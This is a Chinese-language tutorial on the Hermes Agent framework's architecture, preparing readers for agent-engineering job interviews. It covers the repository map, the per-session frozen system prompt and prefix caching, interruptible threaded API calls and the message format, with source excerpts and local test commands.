**Hermes Agent 工程化教程**

学习闭环、常驻 Gateway 与 Cron 一等公民：机制剖析、源码对照与面试表达

基于 NousResearch/hermes-agent@9286307 真实源码 + 纯 Python mini_hermes（零第三方依赖）

面向 Agent 算法工程师 / Agent 产品经理求职与个人能力成长

配套源码：hermes_agent_tutorial/（32 个离线案例 · 32 份快照 · unittest 测试 · mini_hermes）

2026 年 12 月

# 前言

## 1. 为什么要单独学 Hermes Agent

这本教程讲的 Hermes Agent，是 Nous Research 以 MIT 协议开源的 agent 框架（agent framework），仓库 `NousResearch/hermes-agent`。请注意它和同名的 Hermes 开源模型系列（Hermes 权重模型）没有关系：本教程只讲框架侧的 Harness 实现，不涉及模型权重、预训练或对齐。官方文档对它的定位不是某个垂直场景的工具，而是一个可以长期运行、越用越懂你的通用 agent；官方架构页把它称为 “the only agent with a built-in learning loop”（唯一内建学习闭环的 agent），这一口径我们在第三篇会逐机制拆开验证。

之所以把它单独立成一本机制级教程，是因为它在 Harness 谱系里占的位置和前面几份教程都不同。`OpenCode` 那一本面对的是编码终端：一个一次性回合的 CLI，隔离主要来自操作系统级沙箱，会话结束就离开；`DeerFlow` 那一本面对的是研究平台：以图运行时（graph runtime）编排多子代理，重点是任务拆解与检索编排；`DeepAgents` 那一本面对的是嵌入库：作为一组可复用组件被别的 Python 程序 import，重点是子代理、记忆与反思组合。而 Hermes 是 gateway-first 的长驻 agent：核心 `AIAgent` 活在一个常驻进程里，被 CLI、聊天平台、定时任务、子代理等多个入口复用，自带记忆、技能、检索、轨迹导出和无人值守安全边界。换句话说，前三本回答的是“agent 这一回合怎么跑”，Hermes 这本回答的是“agent 一直在线、跨天跨周地演化，框架要承担什么”。

这个差异直接决定了阅读时要特别盯住的几件事：会话内的 prompt 为什么要冻结、记忆为什么必须有字数上限、自写技能为什么还需要一个 Curator 定期修剪、定时任务为什么每次要起一个全新无历史的 agent、没人可问的时候审批缺口由谁补。这些问题在一次性 CLI 里基本不存在，恰恰是面试里区分“调过 SDK”和“写过生产级 Harness”的地方。

## 2. 五大特色定位（先看落点，再回来看机制）

Hermes 可以讲的组件很多，但真正构成它“定位”的是下面五件事。每条先给一句话定位和章节落点，机制细节在对应章节展开，第 29 章再逐条拆它的代价与取舍。

特色一：内建学习闭环（learning loop）。 普通教程里的记忆和技能多是“人写好、框架加载”；Hermes 把“写、改、清理”都做进了运行时：有界记忆 `MEMORY.md`/`USER.md` 由 `memory` 工具写盘，历史会话走 SQLite FTS5 全文检索，复杂任务结束后 agent 可以自起草、自修改 `SKILL.md`，后台 Curator 定期把技能从 `active` 修剪到 `stale`、`archived`。落点：第三篇第 12–17 章，第 28 章综合案例把整条闭环串起来，第 29 章讲写满、退化与备份的代价。

特色二：Gateway 常驻与多平台接入。 一个常驻的 Gateway 进程统一托管 25+ 消息平台适配器（官方文档口径；仓库 `plugins/platforms` 目录下实测即有 21 个平台插件目录，其余内置在 `gateway/platforms`），把 `MessageEvent` 路由到带历史的 `AIAgent`，再把答复回传平台；会话按平台与会话键隔离，人格与记忆跨平台共享。落点：第 2 章讲 Gateway 路由、授权、配对与会话键，第 26 章讲同一回合在 CLI 与聊天平台两套渲染器下的表达差异。

特色三：Cron 是一等公民，而不是定时跑 shell。 定时任务以 JSON 声明式存储，可挂技能与脚本；每次触发新建一个无历史的 `AIAgent`，注入技能、执行 prompt、把结果投递到任意平台。它不是“到点执行一条命令”，而是“到点跑一次带技能的完整 agent 回合”，无人值守因此带来新的安全问题。落点：第 24 章讲 Cron 调度与投递，第 25 章讲无人值守安全边界。

特色四：模型中立 + 多执行后端。 三种 API 模式（`chat_completions`、`codex_responses`、`anthropic_messages`）在发请求前收敛到同一套内部消息格式；主模型遇 429/5xx/401/403 按回退链切换并可刷新凭据。终端执行侧内建 7 个后端（local、Docker、SSH、Daytona、Modal、Vercel Sandbox、device），另可经插件目录注册（如 Singularity）。“换模型不改代码”和“换执行环境不改 agent”都被做成运行时解析，而不是散落在各处的 if-else。落点：第 8、9 章讲 API 模式、provider 与回退链，第 19、20 章讲执行后端与文件/搜索/浏览器工具。

特色五：为长驻与缓存设计。 Prompt 分 `stable → context → volatile` 三层且会话中冻结；记忆以会话开始时的冻结快照注入；API 调用与工具执行可中断；迭代预算父子各自独立；压缩时工具调用与结果成对不拆。这些约束都服务于“一直在线、随时插话、上游前缀缓存不失效”，是长驻 agent 与一次性 CLI 的根本分野。落点：第 10、11 章讲 Prompt 三层与压缩缓存，第 7 章讲可中断调用、工具并发与预算。

## 3. 双轨读法：真实锁定源码 + 零依赖教学镜像

本教程沿用双轨（dual-track）写法，两条轨道对照着读。

第一条轨：真实锁定源码。 基线是 `NousResearch/hermes-agent` 的 `main` 分支，锁定 commit `9286307440b6863055f4bba3e2e643b0f7beead5`，本机快照在 `D:\日常办公\harness-tutorial\_refs\hermes-agent`（`word/build_word.py` 的 `REAL_SRC` 默认值，可用环境变量 `HERMES_SRC_ROOT` 覆盖）。讲义里用 include 指令（`real:路径#La-Lb`）嵌入的就是这份快照里的真实文件、真实行号。文档（hermes-agent.nousresearch.com/docs）与源码口径不一致时，以锁定源码为准，讲义会标注“文档口径 / 锁定源码口径”，已知冲突清单见 `docs/source_map.md` 的“口径对照”表。

第二条轨：零第三方依赖教学镜像 `mini_hermes`。 包位于本工程 `mini_hermes/`，Python 3.12+（本机实测 3.13.16），只使用标准库：`sqlite3` 自带 FTS5，`threading` 模拟可中断调用，`concurrent.futures` 做工具并发。它把真实工程里的状态机、契约和失败路径保留下来，剥掉生产级的 provider 客户端、配置体系和平台适配，便于在没有外网、没有密钥的本地环境把机制跑到可观测。

为什么把核心写成同步的、教学友好的镜像，反而利于嵌入理解？真实工程为了支持流式、回调、多平台并发，循环被拆进大量 mixin 与 `turn_*.py`；先在 `mini_hermes` 里看清“一条消息从入队到落盘”的九步生命周期，再回到真实源码按图索骥，比直接在 1000+ 文件里追踪调用链高效。对照读法建议：先读小节正文的机制结论，再读 `mini_hermes` 对应模块看清数据结构与分支，最后回到 include 进来的真实源码选段，看生产工程如何把同一件事做厚。附录 B 给出每章“真实文件/符号 ↔ `mini_hermes` 模块”的定位表。

## 4. 全书结构与导航

全书沿用统一体例：第零篇 4 节前置课 + 六篇 31 章 + 附录 A–E，共 32 个案例（前置课 2 个 `prelude_*` + `demo_01` 至 `demo_30`）。每章按五段式展开：本章目标与前置、术语卡、真实源码逐段讲解、动手验证、自测题与答案。篇章与章节范围如下表。

| 篇 | 章节范围 | 主题 |
|---|---|---|
| 第零篇 | 0.1–0.4 | 前置课：仓库与双轨读法、同步循环与冻结快照、统一消息格式、Harness 组成总图 |
| 第一篇 | 第 1–5 章 | 入口、常驻与状态：五种入口、Gateway 平台层、SQLite+FTS5 会话持久化、Profile 与插件、ACP 与批处理 |
| 第二篇 | 第 6–11 章 | 核心循环与模型接入：单轮生命周期、可中断调用与预算、多 Provider 与三种 API 模式、回退链、Prompt 三层、压缩与缓存 |
| 第三篇 | 第 12–17 章 | 学习闭环：有界记忆、session_search、技能自写、Curator 自进化、外部记忆提供者、轨迹与训练数据闭环 |
| 第四篇 | 第 18–23 章 | 工具、执行后端与沙箱边界：注册表、七种终端后端、文件/搜索/Web/浏览器、审批与钩子、MCP 动态接入、子代理 |
| 第五篇 | 第 24–27 章 | 长驻与无人值守：Cron 一等公民、无人值守安全边界、SOUL.md 与多平台表达、回调与可观测排障 |
| 第六篇 | 第 28–31 章 | 综合、对照与求职：学习闭环综合案例、特色代价与设计取舍、与其他 Harness 对照、面试三档表达 |
| 附录 | A–E | 术语表、真实源码定位表、案例索引、命令速查与测试清单、学习进度记录模板 |

阅读顺序上，第零篇四节是读后续章节的公共地基；第一篇先建立“一个 `AIAgent`、多个入口”的全局观；第二篇把单轮循环讲透；第三篇是本教程的戏眼；第四、五篇分别覆盖工具侧与长驻侧；第六篇回到综合案例与求职表达。时间紧的读者可以先读第 0.4 节的组成总图，再按自己目标跳读对应篇章。

## 5. 运行环境、命令约定与快照口径

所有命令默认在工程根目录 `D:\日常办公\harness-tutorial\hermes_agent_tutorial` 下执行。本机为 Windows，PowerShell 环境；控制台含中文输出时，先设置 UTF-8 编码，避免快照比对时出现乱码差异：

```
$env:PYTHONIOENCODING='utf-8'
```

常用命令约定如下：

- 跑全部案例并与快照比对（全量快照校验，任一不一致返回非 0）：`python demos\run_all.py --check`

- 修改案例或快照后重新生成全部快照：`python demos\run_all.py --update`

- 跑单个案例：`python demos\demo_NN_xxx.py`；前置课案例为 `python demos\prelude_frozen_prompt.py`、`python demos\prelude_message_alternation.py`

- 跑单元测试（`tests/` 下为 `unittest` 用例）：`python -m unittest discover tests -q`

- 由 `word/content/*.md` 重新组装 Word 讲义：`python word\build_word.py`

快照位于 `outputs\expected\<stem>.txt`：每个案例的标准输出经 `demos/_support.py` 归一化后写入对应快照；`--check` 逐行比对，案例行为改变时要么改代码、要么用 `--update` 刷新快照，不允许手改快照去迁就错误输出。`outputs\_work\` 下是各案例运行时产生的工作目录与会话库，属于可再生产物。

口径上再强调一次：讲义中出现的函数名、常量、阈值、文件路径都以锁定 commit 的真实源码或 `mini_hermes` 教学镜像为准；真实工程未实现、仅教学简化的行为，会明确标注“mini 版简化”；文档口径与源码口径冲突时，两处都写，以源码为准。

## 6. 读者假设、读完目标与表达口径

这本教程面向准备应聘 Agent 算法工程师 / Agent 产品经理岗位的读者，假定你已经掌握 Python 基础语法、了解 LLM 与 prompt 的基本概念，看过至少一个 agent 示例（ReAct 或工具调用流程即可），但不要求你读过 Hermes 源码、也不要求你有生产级 Harness 开发经验。文风按机制级深度要求：每个组件都落到“代码里是什么、为什么这么设计、代价是什么”，不做科普式泛泛介绍；术语首次出现给出英文原词，表格用于对照且不超过 6 列。

读完本书，你应当能够：在源码层面讲清 Hermes 的入口、循环、消息协议、记忆/技能/检索、工具与执行后端、Gateway 与 Cron、可观测与安全边界；能对照 `docs/source_map.md` 把讲义结论定位到真实文件与符号；能跑通 32 个案例及其快照校验，并解释每个案例验证的是哪条契约、哪条失败路径。

求职表达上，全书以第 31 章的三档表达收口：30 秒讲清 Hermes 是什么、解决什么问题；3 分钟按“入口—循环—学习闭环—长驻约束”讲清架构；10 分钟用第 28 章综合案例的事件链，讲清一条会学习的每周任务如何跨“两次会话 + 一次 cron”跑通，并能应答记忆上限、技能审批、Curator 恢复、无人值守审批、同步循环可中断、多平台共享核心、Prompt 稳定性与记忆更新如何共存等高频追问。

# 第零篇 前置课

第零篇是读后续 31 章之前的公共地基：先认识真实仓库的目录地图与双轨读法（0.1），再把后面反复出现的三个底层约定讲透——同步循环与冻结快照（0.2）、统一消息格式与工具调用协议（0.3）、Harness 组成总图与两条主链路（0.4）。这一篇不展开某个业务子系统，目的是让你在读到具体章节时，知道“这段代码在整张图的哪一格”。

## 0.1 仓库与双轨读法

### 一、本章目标与前置

1. 目标 1：建立真实 `hermes-agent` 仓库的目录心智图，能说出每个顶层目录装的是什么、大致文件量，以及 `AIAgent` 门面在哪个文件。

2. 目标 2：理解本教程的双轨写法——锁定 commit 的真实源码选段 + 零第三方依赖的 `mini_hermes` 教学镜像，知道两条轨各自的边界。

3. 目标 3：掌握本工程的最小运行方式：跑单元测试、跑单个案例、跑全量快照校验。

前置：不要求先读任何章节；建议先浏览 `docs/outline.md` 的“Harness 组成 → 真实落点 → 教学映射”表，再进入本节。需要区分两个同名概念：Hermes Agent（本教程讲的框架）与 Hermes 模型权重（不在本书范围）。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| AIAgent | 框架的核心门面类，一个可会话、可中断、可压缩、可接工具的 agent 实例 | 真实仓库 `run_agent.py:216` |
| GatewayRunner | 常驻 Gateway 的控制器：托管适配器、把消息路由到 AIAgent、把答复回传平台 | 第 2 章，本节先点名 |
| 锁定 commit（locked commit） | 教程基线对应的源码版本号，行号与锚点只对该 commit 有意义 | 本节双轨读法 |
| mini_hermes | 本工程内的零依赖教学镜像，保留状态机与契约，剥掉生产级客户端与配置体系 | 本工程 `mini_hermes/` 目录 |
| AGENTS.md | 仓库根的开发约定文档，记录设计原则与评审规则 | 本节真实选段 |
| HERMES_HOME | 单个 profile 的独立主目录，存放配置、记忆、会话库、Gateway PID | 第 4 章展开 |

### 三、真实源码逐段讲解

目录地图。 下面是锁定快照 `D:\日常办公\harness-tutorial\_refs\hermes-agent` 的顶层地图；文件量为该目录下 `.py` 文件数（按实测统计，不按文档说法）。

```
hermes-agent/
├── run_agent.py          # AIAgent 门面（class AIAgent，混合各 mixin），1645 行
├── cli.py / batch_runner.py / hermes_bootstrap.py
├── agent/                # 核心循环、Prompt、记忆、压缩、Curator、子代理等，586 个 py
├── tools/                # 工具注册表、schema、调用分发、执行环境与 MCP，303 个 py
├── gateway/              # 常驻 Gateway 与平台路由，484 个 py（run.py 4844 行）
├── hermes_cli/           # CLI 命令、配置默认值、Profile 与插件管理，1083 个 py
├── persistence/          # SQLite 会话库、全文检索、会话血缘与留存，191 个 py
├── cron/                 # 定时任务定义、调度器与触发投递，72 个 py
├── plugins/              # 平台适配器与记忆/上下文引擎等插件，314 个 py
├── acp_adapter/          # ACP（stdio / JSON-RPC）编辑器适配，21 个 py
├── skills/               # 内置技能定义，52 个 py
└── terminal_backends/    # 可插拔终端执行后端（内建 local/docker/ssh/daytona/modal/vercel_sandbox/device + 插件），53 个 py
```

各目录的职责一句话：`agent/` 是“想一轮”的循环与状态；`tools/` 是“动手”的工具注册、分发与执行环境；`gateway/` 是“被谁叫起来”的常驻入口；`persistence/` 是“记得住”的会话库与检索；`cron/` 是“到点自己跑”的定时任务；`hermes_cli/` 与 `plugins/` 承载配置、Profile、命令与插件扩展；`acp_adapter/` 把 agent 暴露给编辑器；`terminal_backends/` 管命令在哪个隔离环境里执行。

先看仓库自带的开发约定。 根目录 `AGENTS.md` 是真实工程的设计与评审准则，其中“per-conversation prompt caching is sacred”（会话内 prompt 缓存是神圣不可破坏的）这一条，正是第 0.2 节冻结快照、第 10 章三层 Prompt 的设计出发点：会话中途改记忆、换工具集、重建系统 prompt，都会打掉上游缓存前缀，放大成本。

```
# ── hermes-agent/AGENTS.md（第 1–18 行，文件共 171 行）
# Hermes Agent - Development Guide

Read each area's auto-loaded `AGENTS.md` before editing. `scripts/check`: 12k chars here,
30k per chain. Long form: `apps/docs/content/en/developer-guide/`.

**Never give up on the right solution.**

## Design and review rules

One core serves CLI, TUI, Desktop, web, ACP and messaging. Extend via plugins and skills.

- **Make every effort to keep existing workflows working across updates.** When making
  changes or reviewing PRs, ask: what might users reasonably rely on today, even if it’s
  undocumented? A new prompt can break an unattended job even when the feature still works
  interactively. Take that risk seriously, including for security fixes. Look for a way to
  preserve the workflow and the protection. Weigh any unavoidable disruption against the
  benefit before recommending the change.
- **Per-conversation prompt caching is sacred.** Mutating past context, swapping toolsets,
```

门面类长什么样。 `run_agent.py` 是入口门面，`class AIAgent` 通过继承一组 mixin 拼装出流式、中断、持久化、压缩、回调等能力；真实工程把“一个 agent 能做什么”拆在多个 mixin 与 `turn_*.py` 文件里，教学镜像则把它收敛成 `mini_hermes/loop.py` 里的一个 `AIAgent` 类。下面这段是真实门面的类声明头部。

```
# ── hermes-agent/run_agent.py（第 216–230 行，文件共 1645 行）
class AIAgent(
    ClientLifecycleMixin, StreamDeliveryMixin, StatusOutputMixin, ApiRequestHooksMixin, ApiErrorSummaryMixin,
    InterruptControlMixin, TurnExplainersMixin, ActivityTrackingMixin, RateLimitCreditsMixin,
    SessionPersistenceMixin, CompressionFacadeMixin, TurnFacadeMixin, VisionMessagePrepMixin, ReasoningParamsMixin,
):
    """AI Agent with tool calling capabilities."""

    _TOOL_CALL_ARGUMENTS_CORRUPTION_MARKER = (
        "[hermes-agent: tool call arguments were corrupted in this session and "
        "have been dropped to keep the conversation alive. See issue #15236.]"
    )

    @property
    def base_url(self) -> str:
        return self._base_url
```

为什么是“真实 Python 选段 + 无依赖 mini 镜像”。 真实工程为了流式输出、20+ 回调形参、多平台并发，循环被拆进上百个文件；直接在里面追一条消息的生命周期，很容易迷失在 mixin 继承和事件回调里。`mini_hermes` 用标准库把同一套契约（消息格式、交替规则、冻结 prompt、可中断调用、工具并发、有界记忆、技能索引、Cron 触发等）重写成可在本地无密钥运行的小内核。两条轨的分工是：真实选段告诉你生产代码里符号、阈值、路径到底是什么；教学镜像帮你把状态机和失败路径跑在眼前。二者对应关系见附录 B，冲突时以锁定源码为准。

教学镜像的入口长这样。 `mini_hermes/__init__.py` 头部声明了“零依赖、仅标准库”，并把 21 个模块的公开符号一次性导出——读 demo 或 tests 时，`from mini_hermes import AIAgent, HermesConfig, ScriptedModel` 这一行就能看到整个内核的能力面。

```
# ── mini_hermes/__init__.py（第 1–4 行，文件共 31 行）
"""mini_hermes —— Hermes Agent 的零依赖教学内核（Python 3.12+，仅标准库）。

与真实源码的对应关系见各模块头部注释与讲义附录 B。导入本包不做任何 I/O。
"""
```

先文档后代码的读法。 建议每个小节先读正文结论与术语卡，再进 `mini_hermes` 对应模块看数据结构与分支，最后回到 include 进来的真实源码选段，看生产实现如何把同一件事做厚。不要一上来就通读真实仓库：`hermes_cli/` 有 1083 个 py、`gateway/run.py` 单文件 4844 行，通读收益很低。

规模感与配置侧。 除上面列出的源码目录，仓库根还有一批状态与工具脚本：`hermes_constants.py` 存常量与阈值，`session_keys.py` 管会话键推导，`toolsets.py` 与 `toolset_distributions.py` 管工具集分组，`trajectory_compressor.py` 与 `lineage_adoption.py` 管轨迹压缩与会话血缘；配置体系集中在 `hermes_cli/`，Profile 之间靠独立 `HERMES_HOME` 隔离配置、记忆、会话库与 Gateway 进程号（第 4 章展开）。对初学者而言，先记住“循环在 `agent/`、工具在 `tools/`、入口在 `gateway/` 与 `cli.py`、状态在 `persistence/`”这条主线，其余目录随章节再回来认。

为什么同步核心反而利于嵌入。 真实工程对外提供 CLI、Gateway、ACP、批处理、Python 库等多种入口，循环本身保持同步风格，回调与流式交付由 mixin 与外层线程承担；这样被别的程序当作库调用时，调用方拿到的是一条可顺序追踪的回合流程，而不是一上来就要接管事件循环。教学镜像延续这一选择：`run_conversation` 是同步方法，只有 HTTP 请求被放进子线程，既保留可中断能力，又不把并发模型压给读代码的人。

### 四、动手验证

在工程根目录 `D:\日常办公\harness-tutorial\hermes_agent_tutorial` 下，先跑单元测试（`tests/` 下为 `unittest` 用例）：

```
$env:PYTHONIOENCODING='utf-8'
python -m unittest discover tests -q
```

应当看到全部用例通过（`OK` 结尾，无 `FAILED`）。再跑一次全量案例快照校验，确认教学内核与预期快照一致：

```
python demos\run_all.py --check
```

该命令逐个运行 `prelude_*` 与 `demo_01`–`demo_30` 共 32 个案例，与 `outputs\expected\<stem>.txt` 逐行比对；任一案例输出漂移都会返回非 0 并打印首个差异行。本节先不要求读懂案例内部，确认“环境能跑通、测试是绿的”即可。

### 五、自测题与答案

1. 真实仓库里 `AIAgent` 定义在哪个文件、哪一行？

答案：`run_agent.py:216`（`class AIAgent`），它通过继承一组 mixin 获得流式、中断、持久化、压缩等能力。教学镜像对应 `mini_hermes/loop.py` 的 `AIAgent` 类。

2. 本教程的两条轨分别是什么？冲突时以谁为准？

答案：锁定 commit `9286307440b6863055f4bba3e2e643b0f7beead5` 的真实源码选段，加上零依赖的 `mini_hermes` 教学镜像；文档口径与源码口径不一致时以锁定源码为准，讲义标注两种口径，冲突清单见 `docs/source_map.md`。

3. `gateway/`、`cron/`、`persistence/` 三个目录各自装的是什么？

答案：`gateway/` 是常驻平台路由与消息适配；`cron/` 是定时任务定义、调度与触发投递；`persistence/` 是 SQLite 会话库、FTS5 检索、会话血缘与留存。

4. 面试追问：为什么不直接让学员通读真实仓库，而要先读一个教学镜像？

答案：真实工程把循环拆进上百个 mixin 与 `turn_*.py`，新读者容易迷失在继承链与回调里；教学镜像先把消息生命周期、契约与失败路径收敛成可运行的小内核，看清状态机后再回到真实源码按图索骥，效率更高。代价是镜像剥掉了生产级客户端、配置体系与平台适配，不能当作生产实现使用。

## 0.2 同步循环、冻结快照与线程

### 一、本章目标与前置

1. 目标 1：看清同步 `run_conversation` 的主流程，以及 API 请求为什么放到后台线程、主线程靠 `threading.Event` 等待与中断。

2. 目标 2：理解消息历史是纯 `list[dict]`，以及“会话内冻结系统 prompt”为什么是缓存友好的设计。

3. 目标 3：能说出中途往 prompt 里加东西会怎样破坏前缀缓存，并在案例里复现这一现象。

前置：第 0.1 节的目录地图；先读 `mini_hermes/prompt.py` 的 `FrozenPrompt` 与 `mini_hermes/loop.py` 的 `_interruptible_api_call`。第 6、7 章会把单轮生命周期与可中断调用展开讲透，本节只读读源码必需的最小集合。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| run_conversation | AIAgent 的单轮入口：追加用户消息 → 复用冻结 prompt → 可中断 API 调用 → 工具回环 → 落盘返回 | `mini_hermes/loop.py` |
| threading.Event | 线程间信号量：子线程发请求，主线程轮询 `is_set()` 决定是否中断 | `_interruptible_api_call` |
| 冻结快照（frozen snapshot） | 一个会话只构建一次系统 prompt，记忆以会话开始时的快照注入，中途改写不影响本轮 | `FrozenPrompt` |
| 前缀缓存（prefix cache） | 上游模型按消息前缀命中缓存；前缀字节一旦改变，其后全部重算 | 三层 Prompt 设计的动因 |
| volatile 层 | 三层 prompt 中最易变的一层（记忆、画像、时间），会话开始取快照 | `prompt.py` |
| 可中断调用 | 用户打断后丢弃本次半截响应，且不把半截响应写进历史 | 第 7 章展开 |

### 三、真实源码逐段讲解

三层 prompt 与会话内冻结。 真实工程的 `agent/system_prompt.py` 文件头注释写得很明确：系统 prompt 每个会话构建一次、跨轮复用，只有上下文压缩才触发重建，目的就是保住上游前缀缓存；三层分别是 `stable`（身份、指引、环境提示）、`context`（工作区快照、上下文文件）、`volatile`（技能索引、记忆、USER.md、外部记忆、时间戳）。

```
# ── hermes-agent/agent/system_prompt.py（第 1–12 行，文件共 1040 行）
"""System-prompt assembly for :class:`AIAgent`.

Built once per session and reused across turns (only context compression
triggers a rebuild) so the upstream prefix cache stays warm.  Three tiers are
joined with ``\\n\\n``: ``stable`` (identity, guidance, env hints, coding brief,
platform hints), ``context`` (workspace snapshot, caller ``system_message``,
context files) and ``volatile`` (skills index, memory, USER.md, external memory
provider, timestamp line).  See ``references/system-prompt-invariant.md``.
"""

from __future__ import annotations
```

教学镜像里的冻结快照。 `FrozenPrompt` 把三层渲染结果固化成只读文本，`build_count` 记录构建次数；记忆通过 `render_target` 以会话开始时的快照进入 `volatile` 层。压缩后的重建只刷新 `volatile`，`stable/context` 逐字节保留，这正是保住缓存前缀的关键动作。

```
# ── mini_hermes/prompt.py（第 66–83 行，文件共 161 行）
class FrozenPrompt:
    """一个会话只构建一次 system prompt；记忆以“会话开始时的冻结快照”注入。

    这解释了第 10、12 章的核心矛盾：会话中途改写 MEMORY.md 不会、也不应该改变本轮 prompt，
    只会在下一个会话生效；压缩后的重建必须保持 stable 层字节一致以复用上游前缀缓存。
    """

    def __init__(self, tiers: PromptTiers):
        self.tiers = tiers
        self._text = tiers.render()
        self.build_count = 1

    @classmethod
    def from_sources(cls, *, memory_store=None, **kwargs) -> "FrozenPrompt":
        if memory_store is not None:
            kwargs.setdefault("memory_snapshot", memory_store.render_target("memory"))
            kwargs.setdefault("user_profile", memory_store.render_target("user"))
        return cls(PromptBuilder.build(**kwargs))
```

同步主循环与后台线程分工。 真实工程与教学镜像都用同步写法：主流程在主线程跑 `run_conversation`，真正的 HTTP 请求在子线程执行；主线程循环等待中断信号，一旦被打断就丢弃本次响应返回 `None`，不污染历史。下面是教学镜像的实现：worker 子线程把结果或异常放进 `box`，主线程轮询 `_interrupt_event`，中断即返回 `None`。

```
# ── mini_hermes/loop.py（第 207–227 行，文件共 465 行）
    def _interruptible_api_call(self, api_messages: list[dict[str, Any]], tools: list[dict[str, Any]]) -> LLMResponse | None:
        """后台线程发请求，主线程监听中断；中断后丢弃本次响应，不污染历史。"""
        box: dict[str, Any] = {}

        def worker() -> None:
            try:
                box["resp"] = self._raw_complete(api_messages, tools)
            except Exception as exc:  # noqa: BLE001 - 交回主线程分类
                box["err"] = exc

        t = threading.Thread(target=worker, name="hermes-api-call", daemon=True)
        t.start()
        while t.is_alive():
            if self._interrupt_event.is_set():
                return None
            t.join(0.005)
        if self._interrupt_event.is_set():
            return None
        if "err" in box:
            raise box["err"]
        return box["resp"]
```

这里的分工要点：子线程只负责“把请求发出去、把结果收回来”，不触碰历史；主线程持有消息列表与预算，决定继续、中断还是落盘。为什么中断后不能把半截响应写历史？因为一条残缺的 assistant 消息会破坏第 0.3 节的严格角色交替，也会让后续回放与压缩无法配对；丢弃它，下一轮就是干净的重发。

消息历史就是纯 list of dict。 内部历史是一个普通的 `list[dict]`，每条消息带 `role`、`content` 等字段；没有自定义对象藏着状态。这也是为什么压缩、检索、轨迹导出都能直接遍历这份列表——状态都在消息字典与门面属性里。

一轮流程的顺序预览。 后续第 6 章会逐步拆开 `run_conversation`，这里先建立顺序感：追加用户消息并落盘 → 复用会话内冻结 prompt（首次才构建）→ 预检压缩 → 进入迭代循环：装配请求、叠加临时层与缓存标记、可中断 API 调用 → 有工具调用则回填 assistant、执行工具、按序回填 tool 结果后回到循环 → 纯文本答复落盘返回。记忆快照、预算警告、上下文压力这些易变信息走临时层拼接，不写回系统 prompt、也不进历史；这与冻结快照是同一套设计的两面：稳定前缀保缓存，易变信息不污染前缀。

### 四、动手验证

运行前置课第一个案例：

```
$env:PYTHONIOENCODING='utf-8'
python demos\prelude_frozen_prompt.py
```

对照 `outputs\expected\prelude_frozen_prompt.txt`，关键输出如下：

- 会话 A 开始冻结：`- build_count: 1`，记忆进入 `volatile` 层、不在 `stable` 层。

- 会话进行中改写 `MEMORY.md` 后：`- 本轮 frozen.text 仍是旧快照: True`，`- build_count 未变: 1`——中途写盘不影响本轮 prompt。

- 下一会话新建 `FrozenPrompt`：`- 新会话 volatile 含新记忆: True`，新旧会话文本不相同。

- 压缩后重建：`- stable 字节一致: True`，`- volatile 已刷新（含新记忆）: True`，`- build_count: 2`。

这组输出印证了本节结论：记忆是 `volatile` 层的会话快照，会话中写盘只影响下一会话或压缩边界后的重建；`stable` 层字节稳定以保住缓存前缀。

### 五、自测题与答案

1. 系统 prompt 为什么要在会话内冻结？

答案：上游模型按前缀命中缓存，前缀字节变化会打掉其后全部缓存；冻结后跨轮复用同一前缀，只有压缩触发重建。依据见 `agent/system_prompt.py` 文件头注释与 `mini_hermes/prompt.py` 的 `FrozenPrompt`。

2. API 请求放到子线程后，主线程如何感知中断？

答案：子线程在 `worker` 里发请求并把结果/异常放进 `box`；主线程轮询 `_interrupt_event.is_set()`，置位即返回 `None`（中断），否则等子线程结束后取回结果。依据见 `mini_hermes/loop.py#L207-L227`。

3. 中断时为什么丢弃半截响应，而不是把它存进历史？

答案：残缺 assistant 消息会破坏严格角色交替（第 0.3 节），使后续回放、工具配对与压缩无法成立；丢弃后下一轮是干净重发。教学镜像里 `resp is None` 时直接 `break`，不写历史。

4. 面试追问：会话中途改了 `MEMORY.md`，用户本轮能看到新记忆吗？为什么？

答案：看不到。记忆在会话开始时以冻结快照进入 `volatile` 层，本轮 prompt 已固化；本轮写盘只落进文件，下一会话新建 `FrozenPrompt` 或压缩边界重建时才读到。案例快照中“本轮 frozen.text 仍是旧快照: True”“新会话 volatile 含新记忆: True”即对应这一契约。

## 0.3 统一消息格式与工具调用协议

### 一、本章目标与前置

1. 目标 1：掌握内部统一的 OpenAI 风格消息格式：`role`、`content`、`tool_calls`、`tool_call_id`，推理内容单独放 `reasoning`。

2. 目标 2：记住严格角色交替规则 R1–R6，能判断一组消息序列合法还是非法，并指出违反了哪条。

3. 目标 3：理解工具调用与结果必须成对，压缩边界不能切开一个 tool pair。

前置：第 0.2 节“历史是纯 list of dict”；先读 `mini_hermes/message.py` 的 `validate_alternation` 与 `tool_pairs`。第 8 章再讲三种 API 模式如何把这份内部消息转成各自 wire 格式。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| tool_calls | assistant 消息里携带的待执行工具调用列表，每项含 id、function.name、function.arguments | `message.py` 构造器 |
| tool_call_id | tool 消息回指对应 tool_call 的 id，保证调用与结果可配对 | `tool_result` |
| reasoning | 模型推理内容的独立字段，回放时按 provider 策略决定是否上送，不占 content | `assistant()` |
| 严格交替（strict alternation） | system/user/assistant/tool 按固定规则相邻，不允许连续同类或孤立 tool | `validate_alternation` |
| tool pair | 一条 assistant(tool_calls) 与其后紧随的若干 tool 消息构成的闭区间 | `tool_pairs` |
| wire 格式 | 发请求时各 provider 自己的报文结构；内部消息先收敛，再在适配器里转换 | 第 8 章 |

### 三、真实源码逐段讲解

内部消息模型。 AIAgent 全程使用 OpenAI 风格的 `list[dict]`：`system`/`user`/`assistant`/`tool` 四种角色；assistant 的工具调用放在 `tool_calls`，tool 消息用 `tool_call_id` 回指；推理内容放独立的 `reasoning` 字段，不混进 `content`。真实工程里三种 API 模式在发请求前各自把这份内部消息转成 wire 格式——`agent/anthropic_message_convert.py` 负责 OpenAI 风格到 Anthropic Messages 的转换（含 thinking blocks、tool_use/tool_result 配对、cache_control 落点），`agent/codex_responses_adapter.py` 负责 OpenAI Responses API 的无状态转换与归一化。

四个 agent 级拦截工具。 真实工程里有四个工具需要访问 agent 级状态（会话、记忆、检索、委派），不走普通注册表分发，而是由循环内拦截；这组名单在 `tools/calls.py`。

```
# ── hermes-agent/tools/calls.py（第 69–80 行，文件共 656 行）

# Intercepted by the agent loop (need agent-level state); dispatch returns a stub error.
_AGENT_LOOP_TOOLS = {"todo_list", "memory", "session_search", "delegate_task"}


# Legacy tool-name aliases imported from session_rules.tool_call_entries above (name pinned by model_tools facade).


